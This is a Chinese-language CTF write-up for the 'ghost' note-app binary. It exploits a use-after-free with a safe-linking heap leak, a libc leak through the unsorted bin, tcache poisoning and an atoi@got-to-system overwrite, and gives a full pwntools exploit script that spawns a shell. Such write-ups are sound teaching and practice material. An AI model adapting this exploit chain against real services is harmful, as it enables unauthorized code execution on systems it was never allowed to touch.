# ghost 题解

删掉的便签还能看回来，这题从这里开始。

## 附件

```
$ checksec --file=ghost
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'.'
```

Partial RELRO，GOT 可写；No PIE，地址固定。

```
便签本 v0.1
作者：一个记性不好的人

1. 新建   2. 删除   3. 查看   4. 编辑   5. 退出
>
```

建一条、删一条、再看一眼：

```
> 1
0
size: 16
content: hello
...
> 2
0
删除完成。
（奇怪，便签好像还在。）
> 3
0
hello
```

删完还能读，UAF 到手。

![checksec](images/01-checksec.png)
*图 1*

## 漏洞

附件 strip 了，函数名都没了。用 Ghidra（IDA 按 F5 也一样）看删除那个函数：

![del](images/04-del-ghidra.png)
*图 2：Ghidra 里 del（`FUN_004012d2`）的反编译，`free` 之后没有任何回写*

`DAT_00404088 + i*0x10` 就是 `notes[i].data`，`DAT_00404080` 是 `notes[i].size`，结构体一项 16 字节。`free` 之后没有任何回写，指针没清——UAF 就是这么来的。

再看 `show`：

![show](images/05-show-ghidra.png)
*图 3：Ghidra 里 show（`FUN_00401330`），`write` 的第三个参数是 size*

`write` 的第二个参数是 data，第三个是 size，按长度输出。如果这里用 `puts`，泄漏会在第一个 `\x00` 截断，libc 指针往往只能泄 5、6 个字节；按长度读能一次拿满 0x100。

另外，程序里没有 `system`：

```
$ objdump -R ghost | grep -i system
（空）
```

所以必须自己泄 libc、算地址。

## 泄 heap

2.32 之后 tcache 的 `fd` 是 safe-linking 的：

```
fd = next ^ (chunk 地址 >> 12)
```

chunk0 单独 free 时 `next` 是 NULL：

```
chunk0->fd = chunk0 >> 12
```

`show(0)` 读出来就是 `chunk0 >> 12`，但只有高 52 位，低 12 位不知道。

可以再 free 一个相邻的 chunk1，它成为链头：

```
chunk1->fd = chunk0 ^ (chunk1 >> 12)
```

两个 chunk 在同一个 4KB 页里（`heap+0x2a0` / `heap+0x2d0`），所以
`chunk1 >> 12 == chunk0 >> 12`，正好等于刚才泄出来的值：

```python
chunk0 = fd1 ^ mangled
chunk1 = chunk0 + 0x30
```

不用猜低 12 位。

顺便说一句，freed chunk 的第二个 qword 是 `tcache_key`，每次启动随机，**不是堆指针**，别拿它算基址。

![leak](images/02-leak.png)
*图 4*

## 泄 libc

tcache 每个 size 最多 7 个。把 7 个 `0x110` 塞满，第 8 个就会进 unsorted bin，
头 16 字节是 `[fd][bk]`，都指向 `main_arena + 0x60`：

```python
libc_base = fd - 0x21ace0
```

`0x21ace0` 是这份 libc 的固定偏移，本地用 gdb 量一次就行：

```
$ readelf -sW libc.so.6 | grep ' system@@'
  1481: 0000000000050d70    45 FUNC  WEAK  DEFAULT  15 system@@GLIBC_2.2.5
```

第 8 个 chunk 后面要放一个 guard，不然 free 的时候会直接并进 top，unsorted bin 里什么都没有：

```python
for i in range(2, 10):
    add(i, 0x100, b"C" * 0x100)
add(10, 0x100, b"guard")

for i in range(2, 9):
    dele(i)       # 前 7 个进 tcache
dele(9)           # 第 8 个进 unsorted bin
```

## tcache poisoning

这时 `tcache[0x30]` 是 `chunk1 -> chunk0`，count = 2。把链头 chunk1 的 fd 改成 `notes[14]`：

```python
target = NOTES + 14 * 0x10
edit(1, p64(target ^ (chunk1 >> 12)))
```

malloc 两次：先弹 chunk1（count 2→1），再落到 `notes[14]`（count 1→0）。

改链尾不行：取到链尾时 count 已经是 0，下一次 malloc 直接走 top，poison 不生效。

选 `notes[14]` 是因为它 16 字节对齐（tcache 会检查），而且 `add` 写 0x20 字节
刚好覆盖 `notes[14]` 和 `notes[15]`，都还在数组里。

## 伪造 note，改 atoi@got

`add(14, ...)` 落到 `notes[14]`，写进去的 16 字节就是新的 `{size, data}`：

```python
add(14, 0x20, p64(8) + p64(ATOI_GOT))
```

`notes[14]` 变成 `size = 8, data = atoi@got`。接下来 `edit(14)` 实际执行的是：

```c
read(0, atoi@got, 8);
```

把 `system` 的地址写进去，`atoi@got` 就成了 `system`。菜单每一轮都会调 `atoi`，
下一次输入 `/bin/sh` 就是 `system("/bin/sh")`。

## exp

```python
import time
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './ghost'
elf = ELF(BIN, checksec=False)
libc = ELF('./libc.so.6', checksec=False)

NOTES = 0x404080
ATOI_GOT = elf.got['atoi']
MAIN_ARENA_BINS = 0x21ACE0


def sync(io):
    io.recvuntil(b"> ")


def add(io, i, sz, data):
    io.sendline(b"1")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    io.recvuntil(b"size: ")
    io.sendline(str(sz).encode())
    io.recvuntil(b"content: ")
    io.send(data)
    sync(io)


def dele(io, i):
    io.sendline(b"2")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    sync(io)


def show(io, i, n):
    io.sendline(b"3")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    data = io.recvn(n)
    io.recvline()
    sync(io)
    return data


def edit(io, i, data):
    io.sendline(b"4")
    time.sleep(0.1)
    io.sendline(str(i).encode())
    time.sleep(0.1)
    io.send(data)
    sync(io)


io = process(BIN)
io.recvuntil("记性不好的人".encode())
sync(io)

add(io, 0, 0x20, b"A" * 0x20)
add(io, 1, 0x20, b"B" * 0x20)
dele(io, 0)
mangled = u64(show(io, 0, 0x20)[:8])

for i in range(2, 10):
    add(io, i, 0x100, b"C" * 0x100)
add(io, 10, 0x100, b"guard")
for i in range(2, 9):
    dele(io, i)
dele(io, 9)
libc.address = u64(show(io, 9, 0x100)[:8]) - MAIN_ARENA_BINS

dele(io, 1)
chunk0 = u64(show(io, 1, 0x20)[:8]) ^ mangled
chunk1 = chunk0 + 0x30

target = NOTES + 14 * 0x10
edit(io, 1, p64(target ^ (chunk1 >> 12)))
add(io, 11, 0x20, b"X" * 0x20)
add(io, 14, 0x20, p64(8) + p64(ATOI_GOT))

edit(io, 14, p64(libc.symbols['system']))
io.sendline(b"/bin/sh")
time.sleep(0.3)
io.sendline(b"cat /flag")
time.sleep(0.5)

print(io.recvrepeat(2).decode(errors="replace"), end="")
```

## 跑一下

```
$ cd source && python3 ../writeup/solve.py
[*] chunk0 >> 12 = 0x34571
[+] unsorted fd = 0x7cfc1cdbfce0
[+] libc base = 0x7cfc1cba5000, system = 0x7cfc1cbf5d70
[+] chunk0 = 0x345712a0, chunk1 = 0x345712d0
[+] atoi@got -> system
flag{local_test_flag}
```

![getshell](images/03-getshell.png)
*图 5*
